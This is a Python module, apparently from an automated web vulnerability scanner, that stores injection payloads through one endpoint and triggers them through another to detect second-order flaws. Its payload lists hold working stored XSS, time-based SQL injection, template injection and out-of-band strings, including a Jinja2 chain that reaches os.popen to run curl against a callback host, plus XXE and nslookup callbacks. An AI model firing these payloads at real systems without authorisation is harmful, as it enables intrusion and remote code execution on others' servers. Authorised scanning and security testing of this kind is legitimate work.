"""
Second-Order Injection Engine — Tests stored/delayed injection attacks.

Detects vulnerabilities where a payload is injected via one endpoint (store),
persisted in the backend (database, cache, file), and later triggered when
a different endpoint reads/renders that data (trigger).

Examples:
  - Stored XSS: inject JS in user profile name, fires when admin views users
  - Second-order SQLi: inject SQL in signup form, fires when report query runs
  - Stored SSTI: inject template syntax in bio, fires when email/PDF renders it
  - Blind stored: inject OOB payload that fires when a cron job processes it

Each test uses unique canary IDs so the engine can correlate which injection
fired and through which store→trigger path.

Redis keys:
  second_order:{run_id}:canaries       — Hash of canary_id → injection metadata
  second_order:{run_id}:fired          — Stream of confirmed firings
  second_order:{run_id}:store_trigger  — Hash of discovered store→trigger pairs
"""
from __future__ import annotations

import asyncio
import hashlib
import json
import logging
import os
import re
import time
from dataclasses import asdict, dataclass, field
from typing import Any, Dict, List, Optional, Tuple
from uuid import uuid4

import httpx

logger = logging.getLogger(__name__)

_REDIS_TTL_S = 7200  # 2 hours
_DEFAULT_TRIGGER_DELAY_S = float(os.getenv("SECOND_ORDER_TRIGGER_DELAY_S", "3.0"))
_MAX_PAYLOADS_PER_FIELD = int(os.getenv("SECOND_ORDER_MAX_PAYLOADS", "5"))
_HTTP_TIMEOUT_S = 15.0


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------

@dataclass
class SecondOrderFinding:
    """Full chain documenting a second-order injection."""
    canary_id: str
    vuln_type: str  # "stored_xss", "second_order_sqli", "stored_ssti", "blind_stored"
    store_endpoint: str
    store_method: str
    store_field: str
    store_payload: str
    trigger_endpoint: str
    trigger_method: str
    trigger_response_excerpt: str
    detection_method: str  # "in_band", "oob_dns", "oob_http", "error_based"
    confidence: float
    chain_description: str
    elapsed_s: float
    raw_store_response: str = ""
    raw_trigger_response: str = ""


@dataclass
class StoreTriggerPair:
    """A discovered relationship: data stored via one endpoint is read by another."""
    store_endpoint: str
    store_method: str
    store_fields: List[str]
    trigger_endpoint: str
    trigger_method: str
    confidence: float = 0.0


# ---------------------------------------------------------------------------
# Canary payloads
# ---------------------------------------------------------------------------

def _xss_payloads(canary_id: str) -> List[str]:
    """XSS payloads with embedded canary for detection."""
    return [
        f'"><img src=x onerror="fetch(\'/{canary_id}\')">',
        f"<script>document.title='{canary_id}'</script>",
        f"'><svg/onload=alert('{canary_id}')>",
        f"javascript:/*{canary_id}*/alert(1)",
        f"<details open ontoggle=fetch('/{canary_id}')>",
    ]


def _sqli_payloads(canary_id: str) -> List[str]:
    """SQL injection payloads designed to fire on second-order read."""
    return [
        f"' OR 1=1-- {canary_id}",
        f"'; SELECT pg_sleep(3)-- {canary_id}",
        f"' UNION SELECT '{canary_id}',null,null-- ",
        f"1'; WAITFOR DELAY '0:0:3'-- {canary_id}",
        f"' AND EXTRACTVALUE(1,CONCAT(0x7e,'{canary_id}'))-- ",
    ]


def _ssti_payloads(canary_id: str) -> List[str]:
    """Server-Side Template Injection payloads for common engines."""
    marker = canary_id[:8]
    return [
        f"${{7*7}}{marker}",                          # Generic / EL
        f"{{{{{marker}.__class__}}}}",                 # Jinja2
        f"#{{{marker}.class.name}}",                   # Freemarker
        f"<%= '{marker}' * 2 %>",                      # ERB
        f"{{{{'{marker}' + '{marker}'}}}}",            # Twig / Jinja2
    ]


def _blind_oob_payloads(canary_id: str, canary_url: str) -> List[str]:
    """Out-of-band payloads that phone home when processed."""
    return [
        f'<img src="{canary_url}?c={canary_id}">',
        f"curl {canary_url}?c={canary_id}",
        f"nslookup {canary_id}.{canary_url.split('//')[1] if '//' in canary_url else canary_url}",
        f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{canary_url}?c={canary_id}">]><root>&xxe;</root>',
        f"{{{{request|attr('application')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('curl {canary_url}?c={canary_id}')|attr('read')()}}}}",
    ]


# ---------------------------------------------------------------------------
# SecondOrderInjector
# ---------------------------------------------------------------------------

class SecondOrderInjector:
    """
    Tests stored/delayed injection attacks by injecting payloads via one
    endpoint and triggering them via another.

    Usage:
        injector = SecondOrderInjector(
            run_id="abc123",
            agent_id="xss-01",
            redis_url="redis://...",
        )
        findings = await injector.test_stored_xss(
            profile_endpoints=["/api/user/profile"],
            admin_view_endpoints=["/admin/users", "/api/users/list"],
        )
    """

    def __init__(
        self,
        run_id: str,
        agent_id: str,
        redis_url: str = "",
        base_url: str = "",
        auth_headers: Optional[Dict[str, str]] = None,
        trigger_delay_s: float = _DEFAULT_TRIGGER_DELAY_S,
        oob_callback_domain: str = "",
    ):
        self.run_id = run_id
        self.agent_id = agent_id
        self._redis_url = redis_url or os.getenv("REDIS_URL", "")
        self._base_url = base_url.rstrip("/")
        self._auth_headers = auth_headers or {}
        self._trigger_delay_s = trigger_delay_s
        self._oob_domain = oob_callback_domain or os.getenv("INTERACTSH_CALLBACK_DOMAIN", "")
        self._redis = None
        self._http: Optional[httpx.AsyncClient] = None
        self._findings: List[SecondOrderFinding] = []
        self._canary_registry: Dict[str, Dict[str, Any]] = {}  # canary_id → metadata

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    async def inject_and_trigger(
        self,
        store_endpoint: str,
        trigger_endpoint: str,
        payload: str,
        store_method: str = "POST",
        trigger_method: str = "GET",
        store_field: str = "name",
        store_body: Optional[Dict[str, Any]] = None,
        canary_id: Optional[str] = None,
    ) -> Optional[SecondOrderFinding]:
        """
        Store a payload via one endpoint, then trigger it via another.

        Returns a SecondOrderFinding if the canary was detected in the
        trigger response, else None.
        """
        canary = canary_id or self._make_canary()
        client = await self._get_http()

        # -- STORE phase --
        body = store_body or {}
        body[store_field] = payload
        store_url = self._url(store_endpoint)

        t0 = time.monotonic()
        try:
            if store_method.upper() == "POST":
                store_resp = await client.post(store_url, json=body, headers=self._auth_headers)
            elif store_method.upper() == "PUT":
                store_resp = await client.put(store_url, json=body, headers=self._auth_headers)
            elif store_method.upper() == "PATCH":
                store_resp = await client.patch(store_url, json=body, headers=self._auth_headers)
            else:
                logger.warning("Unsupported store method: %s", store_method)
                return None

            if store_resp.status_code >= 500:
                logger.debug("Store request failed %d for %s", store_resp.status_code, store_endpoint)
                return None
        except Exception as exc:
            logger.debug("Store request error for %s: %s", store_endpoint, exc)
            return None

        # Register canary
        self._register_canary(canary, {
            "store_endpoint": store_endpoint,
            "store_field": store_field,
            "payload": payload,
            "trigger_endpoint": trigger_endpoint,
            "stored_at": time.time(),
        })

        # -- DELAY --
        await asyncio.sleep(self._trigger_delay_s)

        # -- TRIGGER phase --
        trigger_url = self._url(trigger_endpoint)
        try:
            if trigger_method.upper() == "GET":
                trigger_resp = await client.get(trigger_url, headers=self._auth_headers)
            elif trigger_method.upper() == "POST":
                trigger_resp = await client.post(trigger_url, headers=self._auth_headers)
            else:
                trigger_resp = await client.get(trigger_url, headers=self._auth_headers)
        except Exception as exc:
            logger.debug("Trigger request error for %s: %s", trigger_endpoint, exc)
            return None

        elapsed = time.monotonic() - t0
        trigger_body = trigger_resp.text[:8192]

        # -- DETECT --
        detection = self._detect_canary(canary, payload, trigger_body, trigger_resp.status_code)
        if not detection:
            return None

        finding = SecondOrderFinding(
            canary_id=canary,
            vuln_type=detection["vuln_type"],
            store_endpoint=store_endpoint,
            store_method=store_method,
            store_field=store_field,
            store_payload=payload,
            trigger_endpoint=trigger_endpoint,
            trigger_method=trigger_method,
            trigger_response_excerpt=trigger_body[:500],
            detection_method=detection["method"],
            confidence=detection["confidence"],
            chain_description=(
                f"Payload stored via {store_method} {store_endpoint} "
                f"(field: {store_field}), triggered via {trigger_method} "
                f"{trigger_endpoint}. Canary '{canary}' detected in response "
                f"via {detection['method']}."
            ),
            elapsed_s=round(elapsed, 2),
            raw_store_response=store_resp.text[:2048] if store_resp else "",
            raw_trigger_response=trigger_body[:2048],
        )

        self._findings.append(finding)
        self._publish_finding(finding)
        logger.info(
            "[second_order] CONFIRMED %s via %s→%s canary=%s",
            finding.vuln_type, store_endpoint, trigger_endpoint, canary,
        )
        return finding

    async def test_stored_xss(
        self,
        profile_endpoints: List[str],
        admin_view_endpoints: List[str],
        fields: Optional[List[str]] = None,
    ) -> List[SecondOrderFinding]:
        """
        Inject XSS payloads in user-controllable fields, then check if they
        render unescaped in admin views or other user views.
        """
        fields = fields or ["name", "bio", "comment", "description", "title", "display_name"]
        findings: List[SecondOrderFinding] = []

        for store_ep in profile_endpoints:
            for trigger_ep in admin_view_endpoints:
                for fld in fields:
                    canary = self._make_canary()
                    payloads = _xss_payloads(canary)[:_MAX_PAYLOADS_PER_FIELD]

                    for payload in payloads:
                        result = await self.inject_and_trigger(
                            store_endpoint=store_ep,
                            trigger_endpoint=trigger_ep,
                            payload=payload,
                            store_field=fld,
                            canary_id=canary,
                        )
                        if result:
                            result.vuln_type = "stored_xss"
                            findings.append(result)
                            break  # One confirmed payload per field is enough

        return findings

    async def test_second_order_sqli(
        self,
        input_endpoint: str,
        report_endpoint: str,
        fields: Optional[List[str]] = None,
    ) -> List[SecondOrderFinding]:
        """
        Inject SQL payloads in one field, trigger when a report/export/search
        uses that data in a query.
        """
        fields = fields or ["name", "search", "filter", "query", "email", "username"]
        findings: List[SecondOrderFinding] = []

        for fld in fields:
            canary = self._make_canary()
            payloads = _sqli_payloads(canary)[:_MAX_PAYLOADS_PER_FIELD]

            for payload in payloads:
                result = await self.inject_and_trigger(
                    store_endpoint=input_endpoint,
                    trigger_endpoint=report_endpoint,
                    payload=payload,
                    store_field=fld,
                    canary_id=canary,
                )
                if result:
                    result.vuln_type = "second_order_sqli"
                    findings.append(result)
                    break

        return findings

    async def test_stored_ssti(
        self,
        template_endpoints: List[str],
        trigger_endpoints: Optional[List[str]] = None,
        fields: Optional[List[str]] = None,
    ) -> List[SecondOrderFinding]:
        """
        Inject template syntax in user fields, trigger when emails/PDFs/exports
        render them through a template engine.
        """
        trigger_endpoints = trigger_endpoints or template_endpoints
        fields = fields or ["name", "bio", "description", "subject", "message"]
        findings: List[SecondOrderFinding] = []

        for store_ep in template_endpoints:
            for trigger_ep in trigger_endpoints:
                for fld in fields:
                    canary = self._make_canary()
                    payloads = _ssti_payloads(canary)[:_MAX_PAYLOADS_PER_FIELD]

                    for payload in payloads:
                        result = await self.inject_and_trigger(
                            store_endpoint=store_ep,
                            trigger_endpoint=trigger_ep,
                            payload=payload,
                            store_field=fld,
                            canary_id=canary,
                        )
                        if result:
                            result.vuln_type = "stored_ssti"
                            findings.append(result)
                            break

        return findings

    async def test_blind_stored(
        self,
        store_endpoint: str,
        canary_url: str,
        fields: Optional[List[str]] = None,
        store_method: str = "POST",
        delay_s: Optional[float] = None,
    ) -> List[SecondOrderFinding]:
        """
        Inject out-of-band payloads (DNS canary, HTTP callback) that fire
        when the stored data is processed by a background job.

        Unlike in-band tests, this does NOT trigger via a second endpoint.
        Instead, it relies on server-side processing (cron, queue, batch)
        to eventually hit the OOB callback.
        """
        fields = fields or ["name", "url", "webhook", "callback", "import_url", "avatar_url"]
        findings: List[SecondOrderFinding] = []
        actual_delay = delay_s or self._trigger_delay_s * 3  # longer wait for async processing

        if not canary_url and not self._oob_domain:
            logger.warning("[second_order] No canary_url or OOB domain — blind tests skipped")
            return findings

        effective_url = canary_url or f"http://{self.agent_id}.{self._oob_domain}"

        for fld in fields:
            canary = self._make_canary()
            payloads = _blind_oob_payloads(canary, effective_url)[:_MAX_PAYLOADS_PER_FIELD]

            for payload in payloads:
                client = await self._get_http()
                body = {fld: payload}
                store_url = self._url(store_endpoint)

                try:
                    if store_method.upper() == "POST":
                        resp = await client.post(store_url, json=body, headers=self._auth_headers)
                    elif store_method.upper() == "PUT":
                        resp = await client.put(store_url, json=body, headers=self._auth_headers)
                    else:
                        resp = await client.post(store_url, json=body, headers=self._auth_headers)

                    if resp.status_code >= 500:
                        continue
                except Exception:
                    continue

                self._register_canary(canary, {
                    "store_endpoint": store_endpoint,
                    "store_field": fld,
                    "payload": payload,
                    "canary_url": effective_url,
                    "type": "blind_stored",
                    "stored_at": time.time(),
                })

        # Wait for backend processing
        logger.info(
            "[second_order] Blind payloads stored, waiting %.0fs for OOB callbacks...",
            actual_delay,
        )
        await asyncio.sleep(actual_delay)

        # Check for OOB callbacks (the orchestrator polls interactsh and writes
        # to Redis; we check the same stream).
        fired = self._check_oob_callbacks()
        for canary_id, callback_data in fired:
            meta = self._canary_registry.get(canary_id, {})
            finding = SecondOrderFinding(
                canary_id=canary_id,
                vuln_type="blind_stored",
                store_endpoint=meta.get("store_endpoint", store_endpoint),
                store_method=store_method,
                store_field=meta.get("store_field", "unknown"),
                store_payload=meta.get("payload", ""),
                trigger_endpoint="(async backend processing)",
                trigger_method="OOB",
                trigger_response_excerpt=json.dumps(callback_data)[:500],
                detection_method="oob_http" if "http" in str(callback_data) else "oob_dns",
                confidence=0.95,
                chain_description=(
                    f"Blind payload stored via {store_method} {store_endpoint} "
                    f"(field: {meta.get('store_field', '?')}). OOB callback received "
                    f"after async server-side processing."
                ),
                elapsed_s=round(actual_delay, 2),
            )
            findings.append(finding)
            self._findings.append(finding)
            self._publish_finding(finding)

        return findings

    async def discover_store_trigger_pairs(
        self,
        endpoints: List[str],
    ) -> List[StoreTriggerPair]:
        """
        Automatically find which endpoints store data and which read/render it.

        Strategy:
        1. For each endpoint, POST a unique canary value
        2. For each other endpoint, GET and check if the canary appears
        3. Record pairs where stored data is reflected
        """
        pairs: List[StoreTriggerPair] = []
        client = await self._get_http()
        canaries: Dict[str, Dict[str, Any]] = {}  # canary → {endpoint, field}

        # Common user-input fields to try storing
        probe_fields = ["name", "description", "comment", "title", "bio", "note"]

        # Phase 1: Store canary values via POST/PUT to each endpoint
        for ep in endpoints:
            for fld in probe_fields:
                canary = f"vext-probe-{uuid4().hex[:12]}"
                url = self._url(ep)
                body = {fld: canary}
                try:
                    resp = await client.post(url, json=body, headers=self._auth_headers)
                    if resp.status_code < 400:
                        canaries[canary] = {"endpoint": ep, "field": fld}
                except Exception:
                    continue

        if not canaries:
            logger.info("[second_order] No endpoints accepted POST data — discovery aborted")
            return pairs

        await asyncio.sleep(self._trigger_delay_s)

        # Phase 2: Read each endpoint and check for stored canaries
        for ep in endpoints:
            url = self._url(ep)
            try:
                resp = await client.get(url, headers=self._auth_headers)
                if resp.status_code >= 400:
                    continue
                body_text = resp.text[:32768]
            except Exception:
                continue

            for canary, meta in canaries.items():
                if meta["endpoint"] == ep:
                    continue  # Same endpoint is not a second-order pair
                if canary in body_text:
                    pair = StoreTriggerPair(
                        store_endpoint=meta["endpoint"],
                        store_method="POST",
                        store_fields=[meta["field"]],
                        trigger_endpoint=ep,
                        trigger_method="GET",
                        confidence=0.9,
                    )
                    pairs.append(pair)
                    self._save_store_trigger_pair(pair)
                    logger.info(
                        "[second_order] Discovered pair: %s (%s) → %s",
                        meta["endpoint"], meta["field"], ep,
                    )

        return pairs

    @property
    def findings(self) -> List[SecondOrderFinding]:
        return list(self._findings)

    # ------------------------------------------------------------------
    # Detection
    # ------------------------------------------------------------------

    def _detect_canary(
        self,
        canary_id: str,
        payload: str,
        response_body: str,
        status_code: int,
    ) -> Optional[Dict[str, Any]]:
        """Check if the canary or payload effects are visible in the trigger response."""
        body_lower = response_body.lower()

        # Direct canary reflection (strongest signal)
        if canary_id in response_body:
            return {
                "method": "in_band",
                "vuln_type": self._classify_vuln(payload),
                "confidence": 0.95,
            }

        # Payload reflection (may be partially encoded)
        payload_fragments = [
            payload[:20],
            payload.replace("'", "&#39;").replace('"', "&quot;")[:20],
        ]
        for frag in payload_fragments:
            if frag and frag.lower() in body_lower:
                return {
                    "method": "in_band",
                    "vuln_type": self._classify_vuln(payload),
                    "confidence": 0.8,
                }

        # SQL error signatures (second-order SQLi)
        sql_errors = [
            "syntax error", "unclosed quotation", "unterminated string",
            "sql error", "mysql", "postgresql", "sqlite3.operational",
            "ora-", "microsoft ole db", "odbc", "pg_sleep",
        ]
        if any(err in body_lower for err in sql_errors):
            return {
                "method": "error_based",
                "vuln_type": "second_order_sqli",
                "confidence": 0.85,
            }

        # SSTI evaluation signatures (e.g., {{7*7}} → "49")
        if "49" in response_body and "${7*7}" in payload:
            return {
                "method": "in_band",
                "vuln_type": "stored_ssti",
                "confidence": 0.9,
            }

        # Template engine error signatures
        ssti_errors = [
            "templateerror", "jinja2.exceptions", "freemarker",
            "twig", "smarty", "velocity", "template syntax error",
        ]
        if any(err in body_lower for err in ssti_errors):
            return {
                "method": "error_based",
                "vuln_type": "stored_ssti",
                "confidence": 0.7,
            }

        # Server error after injection (weak signal)
        if status_code >= 500:
            return {
                "method": "error_based",
                "vuln_type": self._classify_vuln(payload),
                "confidence": 0.4,
            }

        return None

    @staticmethod
    def _classify_vuln(payload: str) -> str:
        """Classify vulnerability type from payload content."""
        p = payload.lower()
        if any(tag in p for tag in ("<script", "<img", "<svg", "onerror", "onload", "javascript:")):
            return "stored_xss"
        if any(kw in p for kw in ("select", "union", "sleep", "waitfor", "extractvalue", "' or")):
            return "second_order_sqli"
        if any(kw in p for kw in ("{{", "${", "<%", "#{", "__class__")):
            return "stored_ssti"
        return "blind_stored"

    # ------------------------------------------------------------------
    # Canary registry (Redis-backed)
    # ------------------------------------------------------------------

    def _make_canary(self) -> str:
        """Generate a unique canary ID."""
        raw = f"{self.run_id}-{self.agent_id}-{uuid4().hex[:8]}-{time.time()}"
        return f"vx-{hashlib.sha256(raw.encode()).hexdigest()[:16]}"

    def _register_canary(self, canary_id: str, metadata: Dict[str, Any]) -> None:
        """Register a canary in both local cache and Redis."""
        self._canary_registry[canary_id] = metadata
        r = self._get_redis()
        if r:
            try:
                key = f"second_order:{self.run_id}:canaries"
                r.hset(key, canary_id, json.dumps(metadata, default=str))
                r.expire(key, _REDIS_TTL_S)
            except Exception:
                pass

    def _check_oob_callbacks(self) -> List[Tuple[str, Dict[str, Any]]]:
        """Check Redis for OOB callbacks that match registered canaries."""
        fired: List[Tuple[str, Dict[str, Any]]] = []
        r = self._get_redis()
        if not r:
            return fired

        try:
            # The orchestrator's interactsh poller writes to this stream
            stream_key = f"oob_callbacks:{self.run_id}"
            messages = r.xrange(stream_key, count=100)
            if not messages:
                return fired

            for _msg_id, data in messages:
                subdomain = data.get("subdomain", "")
                # Check if any registered canary appears in the callback data
                for canary_id in self._canary_registry:
                    if canary_id in subdomain or canary_id in json.dumps(data):
                        fired.append((canary_id, dict(data)))
                        break
        except Exception as exc:
            logger.debug("[second_order] OOB check error: %s", exc)

        return fired

    # ------------------------------------------------------------------
    # Redis persistence
    # ------------------------------------------------------------------

    def _publish_finding(self, finding: SecondOrderFinding) -> None:
        """Publish a confirmed finding to the Redis stream for other agents."""
        r = self._get_redis()
        if not r:
            return
        try:
            stream_key = f"second_order:{self.run_id}:fired"
            r.xadd(stream_key, {
                "canary_id": finding.canary_id,
                "vuln_type": finding.vuln_type,
                "store_endpoint": finding.store_endpoint,
                "trigger_endpoint": finding.trigger_endpoint,
                "confidence": str(finding.confidence),
                "detection_method": finding.detection_method,
                "ts": str(time.time()),
            }, maxlen=500)
            r.expire(stream_key, _REDIS_TTL_S)
        except Exception:
            pass

    def _save_store_trigger_pair(self, pair: StoreTriggerPair) -> None:
        """Persist a discovered store→trigger pair in Redis."""
        r = self._get_redis()
        if not r:
            return
        try:
            key = f"second_order:{self.run_id}:store_trigger"
            pair_key = f"{pair.store_endpoint}→{pair.trigger_endpoint}"
            r.hset(key, pair_key, json.dumps(asdict(pair)))
            r.expire(key, _REDIS_TTL_S)
        except Exception:
            pass

    def get_known_pairs(self) -> List[StoreTriggerPair]:
        """Load all discovered store→trigger pairs from Redis."""
        r = self._get_redis()
        if not r:
            return []
        pairs = []
        try:
            key = f"second_order:{self.run_id}:store_trigger"
            raw = r.hgetall(key)
            for _k, v in raw.items():
                data = json.loads(v)
                pairs.append(StoreTriggerPair(**data))
        except Exception:
            pass
        return pairs

    # ------------------------------------------------------------------
    # HTTP / Redis helpers
    # ------------------------------------------------------------------

    async def _get_http(self) -> httpx.AsyncClient:
        if self._http is None:
            self._http = httpx.AsyncClient(
                timeout=httpx.Timeout(_HTTP_TIMEOUT_S),
                follow_redirects=True,
                verify=False,
            )
        return self._http

    def _url(self, endpoint: str) -> str:
        """Resolve endpoint to full URL."""
        if endpoint.startswith("http://") or endpoint.startswith("https://"):
            return endpoint
        return f"{self._base_url}{endpoint}"

    def _get_redis(self):
        if self._redis is not None:
            return self._redis
        if not self._redis_url:
            return None
        try:
            from redis import Redis
            self._redis = Redis.from_url(
                self._redis_url, decode_responses=True,
                socket_connect_timeout=5, socket_timeout=5,
            )
        except Exception as exc:
            logger.debug("[second_order] Redis unavailable: %s", exc)
        return self._redis

    async def close(self) -> None:
        """Clean up HTTP client."""
        if self._http:
            await self._http.aclose()
            self._http = None
